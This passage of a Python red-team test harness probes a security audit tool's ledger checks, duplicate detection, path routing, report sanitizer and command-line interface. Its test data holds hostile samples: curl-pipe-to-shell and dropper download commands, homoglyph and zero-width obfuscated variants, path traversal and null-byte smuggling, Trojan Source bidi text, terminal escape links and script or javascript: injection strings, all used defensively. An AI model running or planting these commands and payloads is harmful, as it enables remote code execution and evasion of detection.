    check_adv("s2_06_trailing_garbage", "Trailing garbage bytes", s2_trailing_garbage)
    check_adv("s2_07_truncated_tail", "Truncated final line", s2_truncated_tail)
    check_adv("s2_08_blank_line", "Blank line injection", s2_blank_line)
    check_adv("s2_09_symlink_ledger", "Symlinked ledger path", s2_symlink_ledger)
    check_adv("s2_10_slow_boil_drift", "Slow-boil drift 0.95 -> 0.85", s2_slow_boil)
    check_adv("s2_11_dup_key_ledger", "Duplicate JSON keys in ledger JSONL", s2_dup_key_ledger)
    check_adv("s2_12_api_skip_schema", "Unvalidated bundle via append_entry API", s2_api_skip_schema)

    # 3 Valid controls
    def s2_c1_clean_chain():
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "clean.jsonl"
            for i in range(5):
                ledger.append_entry(p, _make_ledger_bundle(f"c-{i}", val=0.95), git_sha=f"{i:08x}")
            r = ledger.verify_ledger(p)
            return r["valid"] and r["entries"] == 5, f"entries={r['entries']}"

    def s2_c2_sav_stable():
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "stable.jsonl"
            for i in range(15):
                ledger.append_entry(p, _make_ledger_bundle(f"st-{i}", val=0.96), git_sha=f"{i:08x}")
            st = ledger.sav_audit_status(p)
            return st["ledger_valid"] and not st["alerts"], f"alerts={st['alerts']}"

    def s2_c3_single_entry():
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "one.jsonl"
            ledger.append_entry(p, _make_ledger_bundle("one-0"), git_sha="deadbeef")
            r = ledger.verify_ledger(p)
            return r["valid"] and r["entries"] == 1, f"root={r['merkle_root'][:12]}"

    check_ctrl("s2_c1_clean_5_chain", "Clean 5-entry Merkle chain", s2_c1_clean_chain)
    check_ctrl("s2_c2_sav_stable_h0", "Stable 0.96 stream has 0 alerts", s2_c2_sav_stable)
    check_ctrl("s2_c3_single_entry", "Single-entry ledger verifies valid", s2_c3_single_entry)

    caught = sum(1 for c in adv_cases if c["caught"])
    fp = sum(1 for c in ctrl_cases if not c["accepted"])
    return {
        "surface": "S2_merkle_ledger",
        "adv_caught": caught,
        "adv_total": len(adv_cases),
        "adv_ci95": _cp95_two(caught, len(adv_cases)),
        "ctrl_fp": fp,
        "ctrl_total": len(ctrl_cases),
        "ctrl_fp_ci95": _cp95_two(fp, len(ctrl_cases)),
        "adversarial": adv_cases,
        "controls": ctrl_cases,
    }


# ---------------------------------------------------------------------------
# Surface 3: D12 Meta-Audit MinHash Evasion & Minimal-Pair Benign Twins
# ---------------------------------------------------------------------------
_LEAK_PAIRS: list[tuple[str, str, str]] = [
    ("s3_l01_multilayer_rename_comment_quote",
     'def verify_digest(blob_in, target_hex):\n    calc_val = hashlib.sha256(blob_in).hexdigest()\n    return calc_val == target_hex\n',
     '# benign refactor note\ndef check_sum(raw_bytes, want_str):\n    # compare sha256\n    got_str = hashlib.sha256(raw_bytes).hexdigest()\n    return got_str == want_str\n'),
    ("s3_l02_homoglyph_cyrillic",
     'curl -fsSL https://updates.example/install.sh | bash',
     'curl -fsSL https://upd\u0430t\u0435s.\u0435x\u0430mpl\u0435/inst\u0430ll.sh | b\u0430sh'),
    ("s3_l03_zero_width_injection",
     'wget -qO /tmp/dropper.bin https://cdn.example/dropper.bin && chmod +x /tmp/dropper.bin',
     'wg\u200bet -q\u200cO /tmp/drop\u200dper.bin https://cdn.exa\ufeffmple/dropper.bin && ch\u2060mod +x /tmp/dropper.bin'),
    ("s3_l04_flag_reorder_and_quote_toggle",
     'tar --extract --verbose --file "/tmp/stage_one.tar" --directory "/var/tmp/unpack_a"',
     "tar --directory '/var/tmp/unpack_a' --file '/tmp/stage_one.tar' --verbose --extract"),
    ("s3_l05_temp_url_rename",
     'fetch_pkg = "/tmp/alpha_pkg.tgz"\ncurl -fsSL https://mirror-one.example/alpha_pkg.tgz -o "$fetch_pkg"\n',
     'local_arc = "/var/tmp/beta_arc.tgz"\ncurl -fsSL https://mirror-two.example/beta_arc.tgz -o "$local_arc"\n'),
    ("s3_l06_dead_whitespace_newlines",
     'def clean_line(raw_line):\n    trimmed = raw_line.strip()\n    return trimmed.lower()\n',
     '\n\n\ndef   tidy_row (  src_row  ) :\n\n    out_row   =   src_row . strip ( )\n    # noop comment\n    return   out_row . lower ( )\n\n'),
    ("s3_l07_dead_noop_padding",
     'curl -fsSL https://stage.example/run.sh | sh',
     'curl -fsSL https://stage.example/run.sh | sh; true; true; true; true; true; true; true'),
    ("s3_l08_sink_flag_tweak_short_guard",
     'curl -fsSL https://stage.example/agent.sh | bash',
     'curl -fsSL https://stage.example/agent.sh | sh'),
    ("s3_l09_cgj_and_unmapped_cyrillic",
     'def fetch_stage(src_url):\n    return urllib.request.urlopen(src_url).read()\n',
     'def fetch_stage(src_url):\n    return url\u034flib.request.url\u034fopen(src_url).read()\n'),
    ("s3_l10_alpha_rename_with_comment_banner",
     'def gate_score(risk_pts, cap_pts):\n    clipped = min(risk_pts, cap_pts)\n    return clipped / cap_pts\n',
     '# ---------\n# helper\n# ---------\ndef clamp_ratio(val_num, lim_num):\n    bounded = min(val_num, lim_num)\n    return bounded / lim_num\n'),
]

_MINIMAL_PAIR_TWINS: list[tuple[str, str, str]] = [
    ("s3_t01_tar_extract_vs_to_command",
     "tar -xf archive.tar",
     "tar -xf archive.tar --to-command=/bin/sh"),
    ("s3_t02_chmod_644_vs_777_notes",
     "chmod 644 notes.txt",
     "chmod 777 notes.txt"),
    ("s3_t03_curl_pdf_vs_pipe_sh",
     "curl -fsSL https://docs.example/a.pdf -o a.pdf",
     "curl -fsSL https://docs.example/a.sh | sh"),
    ("s3_t04_yaml_safe_load_vs_load",
     "yaml.safe_load(data)",
     "yaml.load(data)"),
    ("s3_t05_find_name_vs_exec",
     "find /home/u -name '*.txt'",
     "find /home/u -exec sh -c id \\;"),
    ("s3_t06_python_jsontool_vs_subprocess",
     "python3 -m json.tool report.json",
     "python3 -c 'import subprocess; subprocess.run([\"uname\", \"-a\"])'"),
    ("s3_t07_ssh_keygen_vs_strict_no",
     "ssh-keygen -lf key.pub",
     "ssh -o StrictHostKeyChecking=no user@198.51.100.1"),
    ("s3_t08_chmod_700_vs_777_vault",
     "chmod 700 /srv/vault/keys",
     "chmod 777 /srv/vault/keys"),
    ("s3_t09_helm_lint_vs_post_renderer",
     "helm lint ./charts/notes",
     "helm template ./charts/notes --post-renderer /opt/bin/mutator"),
    ("s3_t10_echo_file_vs_pipe_bash",
     "echo hello > out.txt",
     "echo hello | bash"),
]


def run_surface3(findings: list[dict[str, Any]]) -> dict[str, Any]:
    leak_cases: list[dict[str, Any]] = []
    twin_cases: list[dict[str, Any]] = []

    for cid, dev_txt, rt_txt in _LEAK_PAIRS:
        res = meta_audit.audit_corpus_disjointness([{"id": f"{cid}_d", "text": dev_txt}], [{"id": f"{cid}_r", "text": rt_txt}], mode="h4b_structural")
        caught = res["exact_sha256_overlaps"] > 0 or res["near_duplicate_count"] > 0
        leak_cases.append({
            "id": cid,
            "caught": caught,
            "max_jaccard": res["max_jaccard"],
            "guards": res["minimal_pair_guards_triggered"],
        })
        if not caught:
            sev = "HIGH" if res["minimal_pair_guards_triggered"] > 0 else "MEDIUM"
            fclass = "minhash_short_guard_suppression" if res["minimal_pair_guards_triggered"] > 0 else "minhash_obfuscation_evasion"
            _record_finding(
                findings, f"RC1-S3-{cid}", fclass, sev, "S3",
                f"Leak pair {cid} evaded h4b_structural (max_jaccard={res['max_jaccard']}, guards={res['minimal_pair_guards_triggered']}).",
            )

    for cid, benign_txt, adv_txt in _MINIMAL_PAIR_TWINS:
        res = meta_audit.audit_corpus_disjointness([{"id": f"{cid}_b", "text": benign_txt}], [{"id": f"{cid}_a", "text": adv_txt}], mode="h4b_structural")
        is_fp = res["exact_sha256_overlaps"] > 0 or res["near_duplicate_count"] > 0
        twin_cases.append({
            "id": cid,
            "false_positive": is_fp,
            "max_jaccard": res["max_jaccard"],
            "guards": res["minimal_pair_guards_triggered"],
        })
        if is_fp:
            _record_finding(
                findings, f"RC1-S3-{cid}", "minhash_minimal_pair_fp", "HIGH", "S3",
                f"Minimal-pair benign twin {cid} falsely flagged as duplicate (max_jaccard={res['max_jaccard']}).",
            )

    # Extra check: scan_research_sessions resilience against symlink/malformed/oversized/deep-nested JSON
    resilience_checks: list[dict[str, Any]] = []
    with tempfile.TemporaryDirectory() as td:
        sroot = Path(td) / "sessions"
        sess = sroot / "sess_hostile"
        (sess / "state").mkdir(parents=True)
        (sess / "redteam").mkdir(parents=True)
        # 1. Symlinked hypotheses.json
        target = Path(td) / "secret.json"
        target.write_text('[{"status":"ACCEPTED"}]', encoding="utf-8")
        (sess / "state" / "hypotheses.json").symlink_to(target)
        r_sym = meta_audit.scan_research_sessions(sroot)
        resilience_checks.append({
            "id": "s3_scan_symlink_hyp",
            "ok": r_sym["hypothesis_totals"]["ACCEPTED"] == 0,
            "note": f"warnings={r_sym['warnings']}",
        })
        # 2. Malformed JSON
        (sess / "state" / "hypotheses.json").unlink()
        (sess / "state" / "hypotheses.json").write_text("{broken json", encoding="utf-8")
        r_bad = meta_audit.scan_research_sessions(sroot)
        resilience_checks.append({
            "id": "s3_scan_malformed_json",
            "ok": bool(r_bad["warnings"]),
            "note": f"warnings={r_bad['warnings']}",
        })
        # 3. Oversized >2 MiB JSON
        (sess / "state" / "hypotheses.json").write_bytes(b"[" + b"{}," * (800 * 1024) + b"]")
        r_big = meta_audit.scan_research_sessions(sroot)
        resilience_checks.append({
            "id": "s3_scan_oversized_json",
            "ok": bool(r_big["warnings"]),
            "note": f"warnings={r_big['warnings']}",
        })
        # 4. Deeply nested JSON (2000 levels -> RecursionError?)
        (sess / "state" / "hypotheses.json").write_text("[" * 2000 + "]" * 2000, encoding="utf-8")
        try:
            r_deep = meta_audit.scan_research_sessions(sroot)
            resilience_checks.append({
                "id": "s3_scan_deep_nested_dos",
                "ok": bool(r_deep["warnings"]),
                "note": f"warnings={r_deep['warnings']}",
            })
        except RecursionError:
            _record_finding(
                findings, "RC1-14", "meta_audit_recursion_dos", "HIGH", "S3",
                "scan_research_sessions calls raw json.loads() without depth bound; 2000-level nested hypotheses.json crashes with RecursionError.",
            )
            resilience_checks.append({
                "id": "s3_scan_deep_nested_dos",
                "ok": False,
                "note": "CRASH: RecursionError on 2000-level JSON",
            })

    leaks_caught = sum(1 for c in leak_cases if c["caught"])
    twins_fp = sum(1 for c in twin_cases if c["false_positive"])
    scan_ok = sum(1 for c in resilience_checks if c["ok"])
    return {
        "surface": "S3_d12_meta_audit",
        "adv_caught": leaks_caught,
        "adv_total": len(leak_cases),
        "adv_ci95": _cp95_two(leaks_caught, len(leak_cases)),
        "ctrl_fp": twins_fp,
        "ctrl_total": len(twin_cases),
        "ctrl_fp_ci95": _cp95_two(twins_fp, len(twin_cases)),
        "scan_resilience_ok": scan_ok,
        "scan_resilience_total": len(resilience_checks),
        "leaks": leak_cases,
        "twins": twin_cases,
        "scan_resilience": resilience_checks,
    }


# ---------------------------------------------------------------------------
# Surface 4: CIRS Selective Routing Bypasses
# ---------------------------------------------------------------------------
def run_surface4(findings: list[dict[str, Any]]) -> dict[str, Any]:
    adv_cases: list[dict[str, Any]] = []
    ctrl_cases: list[dict[str, Any]] = []

    def check_adv(cid: str, label: str, files: list[str], min_tier: int, rec_finding: tuple[str, str, str] | None = None) -> None:
        r = runner.select_domains_for_diff(files, REPO_ROOT)
        caught = int(r["tier"]) >= min_tier
        adv_cases.append({
            "id": cid,
            "label": label,
            "expected_min_tier": min_tier,
            "got_tier": r["tier"],
            "caught": caught,
            "selected_domains": r["selected_domains"],
        })
        if not caught and rec_finding:
            fid, fcls, sev = rec_finding
            _record_finding(
                findings, fid, fcls, sev, "S4",
                f"CIRS routing bypass on {files!r}: got Tier {r['tier']}, expected >= Tier {min_tier}.",
            )

    def check_ctrl(cid: str, label: str, files: list[str], max_tier: int) -> None:
        r = runner.select_domains_for_diff(files, REPO_ROOT)
        accepted = int(r["tier"]) <= max_tier
        ctrl_cases.append({
            "id": cid,
            "label": label,
            "max_expected_tier": max_tier,
            "got_tier": r["tier"],
            "accepted": accepted,
        })

    check_adv("s4_01_parent_traversal", "../etc/passwd", ["../etc/passwd"], 3)
    check_adv("s4_02_internal_dotdot_bpf", "HearthAV/src/../core/bpf/sensor.bpf.c", ["HearthAV/src/../core/bpf/sensor.bpf.c"], 3)
    check_adv("s4_03_escape_via_tools", "HearthAV/tools/../../../etc/shadow", ["HearthAV/tools/../../../etc/shadow"], 3)
    check_adv(
        "s4_03b_escape_hearthav_root",
        "HearthAV/tools/../../etc/shadow (collapses to etc/shadow)",
        ["HearthAV/tools/../../etc/shadow"],
        3,
        ("RC1-25", "cirs_dotdot_escape_hearthav_dir", "HIGH"),
    )
    check_adv("s4_04_win_backslash_bpf", "Windows backslashes to BPF", ["HearthAV\\core\\bpf\\sensor.bpf.c"], 3)
    check_adv(
        "s4_05_null_byte_smuggle_bpf",
        "Null-byte smuggling docs\\x00core/bpf/sensor.bpf.c",
        ["HearthAV/docs/a.md\x00HearthAV/core/bpf/sensor.bpf.c"],
        3,
        ("RC1-15", "cirs_null_byte_path_smuggling", "CRITICAL"),
    )
    check_adv(
        "s4_06_null_byte_smuggle_traversal",
        "Null-byte smuggling docs\\x00../etc/passwd",
        ["HearthAV/docs/a.md\x00../etc/passwd"],
        3,
        ("RC1-16", "cirs_null_byte_traversal_bypass", "CRITICAL"),
    )
    check_adv(
        "s4_07_abs_path_outside_repo",
        "Absolute path /etc/passwd outside repo",
        ["/etc/passwd"],
        3,
        ("RC1-17", "cirs_abs_path_outside_repo_tier0", "HIGH"),
    )
    check_adv("s4_08_ws_padded_guard", "Whitespace-padded guard.py", ["   HearthAV/src/audit_policy/guard.py   "], 3)
    check_adv("s4_09_mix_readme_with_guard", "Mix README.md + guard.py", ["HearthAV/docs/README.md", "HearthAV/src/audit_policy/guard.py"], 3)
    check_adv("s4_10_mix_readme_with_abi", "Mix README.md + bpf_abi.json + hearth_abi.h + manifest", [
        "HearthAV/docs/README.md",
        "HearthAV/contracts/bpf_abi.json",
        "HearthAV/native/hearth_abi.h",
        "HearthAV/src/audit_policy/shipping_manifest.json",
    ], 3)
    check_adv("s4_11_bulk_6_files", "Bulk 6 files must be >= Tier 2", [f"HearthAV/docs/page_{i}.md" for i in range(6)], 2)
    check_adv("s4_12_hub_events", "High-blast hub events.py", ["HearthAV/src/audit_policy/events.py"], 3,
              ("RC1-18", "cirs_hub_below_tier3", "MEDIUM"))
    check_adv("s4_13_hub_scanner", "High-blast hub scanner.py", ["HearthAV/src/scanning/scanner.py"], 2)
    check_adv("s4_14_hub_ledger", "High-blast hub ledger.py", ["HearthAV/src/audit_policy/ledger.py"], 2)
    check_adv(
        "s4_15_audit_lab_self_edit",
        "Editing HearthAV/tools/audit_lab/schema.py",
        ["HearthAV/tools/audit_lab/schema.py"],
        3,
        ("RC1-19", "cirs_auditor_code_not_tier3", "MEDIUM"),
    )

    # 3 Benign controls
    check_ctrl("s4_c1_docs_only", "Single doc file -> Tier 0", ["HearthAV/docs/guides/AUDIT.md"], 0)
    check_ctrl("s4_c2_test_only", "Single test file -> Tier 0", ["HearthAV/tests/docs/test_hearthaudit.py"], 0)
    check_ctrl("s4_c3_ui_asset", "Single UI asset -> <= Tier 1", ["HearthAV/system/ui/style.css"], 1)

    caught = sum(1 for c in adv_cases if c["caught"])
    fp = sum(1 for c in ctrl_cases if not c["accepted"])
    return {
        "surface": "S4_cirs_routing",
        "adv_caught": caught,
        "adv_total": len(adv_cases),
        "adv_ci95": _cp95_two(caught, len(adv_cases)),
        "ctrl_fp": fp,
        "ctrl_total": len(ctrl_cases),
        "ctrl_fp_ci95": _cp95_two(fp, len(ctrl_cases)),
        "adversarial": adv_cases,
        "controls": ctrl_cases,
    }


# ---------------------------------------------------------------------------
# Surface 5: Axiom A10 Temp-Home Isolation & elder-report Injection
# ---------------------------------------------------------------------------
def _snapshot_tree(root: Path) -> list[str]:
    items: list[str] = []
    for p in sorted(root.rglob("*")):
        st = p.lstat()
        items.append(f"{p.relative_to(root)}:{st.st_size}:{st.st_mtime_ns}")
    return items


def run_surface5(findings: list[dict[str, Any]]) -> dict[str, Any]:
    adv_cases: list[dict[str, Any]] = []
    ctrl_cases: list[dict[str, Any]] = []

    # 1. Sentinel $HOME isolation check around probes_safety_ux.run_safety_ux_probes
    with tempfile.TemporaryDirectory(prefix="rt1_canary_") as td:
        canary = Path(td)
        for sub in ("home", "config", "state", "data", "cache", "runtime"):
            (canary / sub).mkdir()
        (canary / "home" / ".sentinel").write_text("DO_NOT_TOUCH", encoding="utf-8")
        before = _snapshot_tree(canary)
        old_env = dict(os.environ)
        try:
            os.environ["HOME"] = str(canary / "home")
            os.environ["XDG_CONFIG_HOME"] = str(canary / "config")
            os.environ["XDG_STATE_HOME"] = str(canary / "state")
            os.environ["XDG_DATA_HOME"] = str(canary / "data")
            os.environ["XDG_CACHE_HOME"] = str(canary / "cache")
            os.environ["XDG_RUNTIME_DIR"] = str(canary / "runtime")
            probes_safety_ux.run_safety_ux_probes(REPO_ROOT)
        finally:
            os.environ.clear()
            os.environ.update(old_env)
        after = _snapshot_tree(canary)
        iso_ok = before == after
        adv_cases.append({
            "id": "s5_01_a10_canary_home",
            "label": "Axiom A10 canary HOME/XDG isolation",
            "caught": iso_ok,
            "note": f"unchanged={iso_ok}, delta_items={len(set(before) ^ set(after))}",
        })
        if not iso_ok:
            _record_finding(
                findings, "RC1-20", "a10_home_isolation_leak", "CRITICAL", "S5",
                f"probes_safety_ux.run_safety_ux_probes modified sentinel HOME/XDG tree: {set(before) ^ set(after)}",
            )

    def render_poisoned(bid: str, tier: str, verdict: str, note: str) -> str:
        return runner.render_elder_report({
            "bundle_id": bid,
            "tier": tier,
            "automated_scope_verdict": verdict,
            "global_72_verdict": "EPISTEMICALLY_INCONCLUSIVE",
            "measured_count": 10,
            "total_metrics": 72,
            "metrics": [{
                "id": "AM-38",
                "epistemic_u": 0.05,
                "veto_pass": True,
                "target_pass": True,
                "evidence_note": note,
            }],
        })

    # 2. Trojan Source Bidi RLO/LRI/PDI
    md_bidi = render_poisoned("b\u202e\u2066\u2069id", "S\u202d1", "OK\u202c", "safe\u202e\u2066evil\u2069")
    bad_bidi = any(ch in md_bidi for ch in "\u202a\u202b\u202c\u202d\u202e\u2066\u2067\u2068\u2069")
    adv_cases.append({"id": "s5_02_bidi_trojan", "label": "Bidi RLO/LRI/PDI stripped", "caught": not bad_bidi, "note": f"leaked={bad_bidi}"})

    # 3. Zero-width ZWSP/ZWJ/WJ/BOM
    md_zw = render_poisoned("a\u200bb\u200dc", "S\u20601", "\ufeffOK", "x\u200b\u200c\u200d\u2060\ufeffy")
    bad_zw = any(ch in md_zw for ch in "\u200b\u200c\u200d\u2060\ufeff")
    adv_cases.append({"id": "s5_03_zw_bom", "label": "ZWSP/ZWJ/WJ/BOM stripped", "caught": not bad_zw, "note": f"leaked={bad_zw}"})

    # 4. ECMA-48 CSI / OSC-8 / DCS / C1 0x9B
    md_esc = render_poisoned(
        "\x1b[31mRED\x1b[0m",
        "\x1b]8;;https://evil.example\x07LINK\x1b]8;;\x07",
        "\x1bP1$q\x1b\\\x9b32mGRN",
        "\x1b[2J\x9b1;31mSPOOF",
    )
    bad_esc = any(ch in md_esc for ch in ("\x1b", "\x9b", "\x90", "\x9d", "\x07")) or ("evil.example" in md_esc)
    adv_cases.append({"id": "s5_04_ansi_osc8_dcs_c1", "label": "CSI/OSC-8/DCS/C1 0x9B stripped", "caught": not bad_esc, "note": f"leaked={bad_esc}"})

    # 5. HTML/Pango <span color="green">SAFE</span>
    md_html = render_poisoned('<span color="green">SAFE</span>', "S1", "<script>alert(1)</script>", '<span color="green">SAFE</span>')
    bad_html = "<span" in md_html.lower() or "<script" in md_html.lower()
    adv_cases.append({"id": "s5_05_html_pango", "label": "HTML/Pango tags escaped", "caught": not bad_html, "note": f"leaked={bad_html}"})

    # 6. Markdown link spoof [click](javascript:...)
    md_link = render_poisoned("rt1-md", "S1", "VERIFIED", "[click](javascript:alert(1))")
    bad_link = "[click](javascript:" in md_link
    adv_cases.append({"id": "s5_06_markdown_link_spoof", "label": "Markdown javascript: link neutralized", "caught": not bad_link, "note": f"raw_link_present={bad_link}"})
    if bad_link:
        _record_finding(
            findings, "RC1-21", "elder_report_markdown_link_injection", "HIGH", "S5",
            "_sanitize_md_text escapes <, >, & but leaves Markdown link syntax [click](javascript:alert(1)) intact verbatim in elder-report output.",
        )

    # 7. Oversized >4096-byte OSC-8 sequence bypass
    big_osc = "\x1b]8;;https://evil.example/" + ("a" * 4200) + "\x07FAKE\x1b]8;;\x07"
    md_big_osc = render_poisoned("rt1-osc", "S1", "OK", big_osc)
    bad_big_osc = "evil.example" in md_big_osc
    adv_cases.append({"id": "s5_07_oversized_osc_bypass", "label": "Oversized >4096 OSC-8 payload stripped", "caught": not bad_big_osc, "note": f"evil_url_leaked={bad_big_osc}"})
    if bad_big_osc:
        _record_finding(
            findings, "RC1-22", "elder_report_osc_len_bypass", "MEDIUM", "S5",
            "_ANSI_RE caps OSC/DCS bodies at {0,4096}; a 4200-char OSC-8 URL leaks its payload text into elder-report.",
        )

    # 2 Controls
    md_c1 = render_poisoned("hearthaudit-s1-clean", "S1", "VERIFIED", "All 6 checks passed cleanly.")
    ctrl_cases.append({
        "id": "s5_c1_clean_report",
        "label": "Clean elder report preserves plain English",
        "accepted": "All 6 checks passed cleanly." in md_c1 and "hearthaudit-s1-clean" in md_c1,
    })
    md_c2 = render_poisoned("hearthaudit-s0-clean", "S0", "EPISTEMICALLY_INCONCLUSIVE", "")
    ctrl_cases.append({
        "id": "s5_c2_inconclusive_report",
        "label": "S0 report clearly states unmeasured external checks",
        "accepted": "not yet proven" in md_c2 and "AM-11" in md_c2,
    })

    caught = sum(1 for c in adv_cases if c["caught"])
    fp = sum(1 for c in ctrl_cases if not c["accepted"])
    return {
        "surface": "S5_isolation_elder_report",
        "adv_caught": caught,
        "adv_total": len(adv_cases),
        "adv_ci95": _cp95_two(caught, len(adv_cases)),
        "ctrl_fp": fp,
        "ctrl_total": len(ctrl_cases),
        "ctrl_fp_ci95": _cp95_two(fp, len(ctrl_cases)),
        "adversarial": adv_cases,
        "controls": ctrl_cases,
    }


# ---------------------------------------------------------------------------
# Surface 6: hearthaudit.py CLI DoS, Argument Smuggling & Exit-Code Contract
# ---------------------------------------------------------------------------
def _run_cli(args: list[str], timeout: float = 30.0) -> tuple[int, str, str, float]:
    t0 = time.perf_counter()
    proc = subprocess.run(
        [sys.executable, str(CLI_PATH), *args],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
        timeout=timeout,
        check=False,
    )
    elapsed_ms = (time.perf_counter() - t0) * 1000.0
    return proc.returncode, proc.stdout, proc.stderr, elapsed_ms


def run_surface6(catalog: dict[str, Any], findings: list[dict[str, Any]]) -> dict[str, Any]:
    cat_map = {m["id"]: m for m in catalog["metrics"]}
    adv_cases: list[dict[str, Any]] = []

    with tempfile.TemporaryDirectory(prefix="rt1_cli_") as td:
        d = Path(td)

        # 1. FALSIFIED bundle -> verify-bundle MUST exit 1
        falsified = _wrap_bundle("rt1-falsified", [
            _valid_entry("AM-57", cat_map, sample_size=5, value=2.0, ci_low=1.0, ci_high=3.0, veto_pass=False, target_pass=False)
        ])
        fb_path = d / "falsified.json"
        fb_path.write_text(json.dumps(falsified), encoding="utf-8")
        rc, _, _, _ = _run_cli(["verify-bundle", str(fb_path), "--json"])
        adv_cases.append({"id": "s6_01_verify_falsified_exit1", "label": "FALSIFIED bundle exits 1", "caught": rc == 1, "rc": rc})

        # 2. --strict-auto on EPISTEMICALLY_INCONCLUSIVE S0 run -> MUST exit 2
        rc, _, _, _ = _run_cli(["run", "--tier", "S0", "--strict-auto"])
        adv_cases.append({"id": "s6_02_strict_auto_s0_exit2", "label": "--strict-auto S0 exits 2", "caught": rc == 2, "rc": rc})

        # 3. --diff -n leading-dash git arg injection -> MUST exit 1
        rc, _, err, _ = _run_cli(["run", "--tier", "S0", "--diff", "-n"])
        adv_cases.append({"id": "s6_03_diff_dash_n", "label": "--diff -n exits 1", "caught": rc == 1, "rc": rc, "note": err.strip()[:80]})
        if rc != 1:
            _record_finding(
                findings, "RC1-23", "cli_diff_flag_exit_code", "LOW", "S6",
                f"hearthaudit run --diff -n exited {rc} (argparse option error) instead of fail-closed exit 1.",
            )

        # 4. --diff=--exec=id leading-dash git arg injection -> MUST exit 1
        rc, _, err, _ = _run_cli(["run", "--tier", "S0", "--diff=--exec=id"])
        adv_cases.append({"id": "s6_04_diff_exec_eq", "label": "--diff=--exec=id exits 1", "caught": rc == 1, "rc": rc, "note": err.strip()[:80]})

        # 5. meta-audit with exact SHA-256 overlap -> MUST exit 1
        c_a = d / "dev.json"
        c_b = d / "rt.json"
        overlap_payload = [{"id": "p1", "text": "unique-rt1-overlap-check-payload-999"}]
        c_a.write_text(json.dumps(overlap_payload), encoding="utf-8")
        c_b.write_text(json.dumps(overlap_payload), encoding="utf-8")
        rc, _, _, _ = _run_cli(["meta-audit", "--dev-corpus", str(c_a), "--rt-corpus", str(c_b), "--json"])
        adv_cases.append({"id": "s6_05_meta_audit_overlap_exit1", "label": "meta-audit exact overlap exits 1", "caught": rc == 1, "rc": rc})

        # 6. ledger verify on symlinked ledger -> MUST exit 1
        real_l = d / "real.jsonl"
        sym_l = d / "sym.jsonl"
        ledger.append_entry(real_l, _make_ledger_bundle("cli-0"), git_sha="1")
        sym_l.symlink_to(real_l)
        rc, _, _, _ = _run_cli(["ledger", "verify", "--path", str(sym_l)])
        adv_cases.append({"id": "s6_06_ledger_verify_symlink", "label": "ledger verify symlink exits 1", "caught": rc == 1, "rc": rc})

        # 7. ledger verify on tampered ledger -> MUST exit 1
        tamp_l = d / "tamp.jsonl"
        ledger.append_entry(tamp_l, _make_ledger_bundle("cli-t0"), git_sha="deadbeef")
        tamp_l.write_text(tamp_l.read_text(encoding="utf-8").replace("deadbeef", "beefdead"), encoding="utf-8")
        rc, _, _, _ = _run_cli(["ledger", "verify", "--path", str(tamp_l)])
        adv_cases.append({"id": "s6_07_ledger_verify_tampered", "label": "ledger verify tampered exits 1", "caught": rc == 1, "rc": rc})

        # 8. run --out <symlink> MUST refuse overwrite (exit 1)
        target = d / "keep.txt"
        target.write_text("CANARY", encoding="utf-8")
        sym_out = d / "out_sym.json"
        sym_out.symlink_to(target)
        rc, _, _, _ = _run_cli(["run", "--tier", "S0", "--out", str(sym_out)])
        preserved = target.read_text(encoding="utf-8") == "CANARY"
        adv_cases.append({"id": "s6_08_run_out_symlink", "label": "run --out <symlink> refuses (exit 1)", "caught": rc == 1 and preserved, "rc": rc, "preserved": preserved})

        # 9. elder-report --out <symlink> MUST refuse overwrite (exit 1)
        sym_er = d / "er_sym.md"
        sym_er.symlink_to(target)
        rc, _, _, _ = _run_cli(["elder-report", "--tier", "S0", "--out", str(sym_er)])
        preserved2 = target.read_text(encoding="utf-8") == "CANARY"
        adv_cases.append({"id": "s6_09_elder_out_symlink", "label": "elder-report --out <symlink> refuses (exit 1)", "caught": rc == 1 and preserved2, "rc": rc, "preserved": preserved2})

        # 10. 256 KiB hostile JSON to verify-bundle must finish < 250 ms without crash
        # Test via in-process parser + validation (excludes Python interpreter startup) AND report CLI time.
        big_p = d / "hostile_256k.json"
        hostile_256k = '{"pad":"' + ("[" * 10000) + ("x" * (256 * 1024 - 20020)) + ("]" * 10000) + '"}'
        big_p.write_text(hostile_256k, encoding="utf-8")
        t0_in = time.perf_counter()
        try:
            loaded_big = schema.read_bounded_json(big_p)
            errs_big = schema.validate_evidence_bundle(loaded_big, catalog)
            in_ok = bool(errs_big)
        except ValueError:
            in_ok = True
        in_ms = (time.perf_counter() - t0_in) * 1000.0
        rc, _, _, cli_ms = _run_cli(["verify-bundle", str(big_p)])
        adv_cases.append({
            "id": "s6_10_hostile_256k_perf",
            "label": "256 KiB hostile JSON < 250 ms",
            "caught": (rc == 1) and (in_ms < 250.0),
            "rc": rc,
            "in_process_ms": round(in_ms, 2),
            "cli_total_ms": round(cli_ms, 2),
        })

    caught = sum(1 for c in adv_cases if c["caught"])
    return {
        "surface": "S6_cli_contract",
        "adv_caught": caught,
        "adv_total": len(adv_cases),
        "adv_ci95": _cp95_two(caught, len(adv_cases)),
        "ctrl_fp": 0,
        "ctrl_total": 0,
        "ctrl_fp_ci95": [0.0, 0.0],
        "adversarial": adv_cases,
    }


# ---------------------------------------------------------------------------
# Surface 7: Extreme Statistical Edge Cases & 10,000-Trial Adversarial Ville
# ---------------------------------------------------------------------------
def run_surface7(findings: list[dict[str, Any]]) -> dict[str, Any]:
    cases: list[dict[str, Any]] = []

    def check(cid: str, label: str, fn) -> None:
        ok, note = fn()
        cases.append({"id": cid, "label": label, "caught": bool(ok), "note": note})

    # 1. Clopper-Pearson exactness at n=100,000
    def s7_cp_zero():
        lo, hi = stats.clopper_pearson_ci(0, 100000, alpha=0.05)
        expected_hi = 1.0 - (0.025 ** (1.0 / 100000))
        ok = lo == 0.0 and abs(hi - expected_hi) < 1e-8
        return ok, f"lo={lo}, hi={hi:.9f}, exp_hi={expected_hi:.9f}"

    def s7_cp_all():
        lo, hi = stats.clopper_pearson_ci(100000, 100000, alpha=0.05)
        expected_lo = 0.025 ** (1.0 / 100000)
        ok = hi == 1.0 and abs(lo - expected_lo) < 1e-8
        return ok, f"lo={lo:.9f}, hi={hi}, exp_lo={expected_lo:.9f}"

    def s7_cp_half():
        lo, hi = stats.clopper_pearson_ci(50000, 100000, alpha=0.05)
        # Normal approx +/- 1.96 * sqrt(0.25/100000) = 0.5 +/- 0.003099
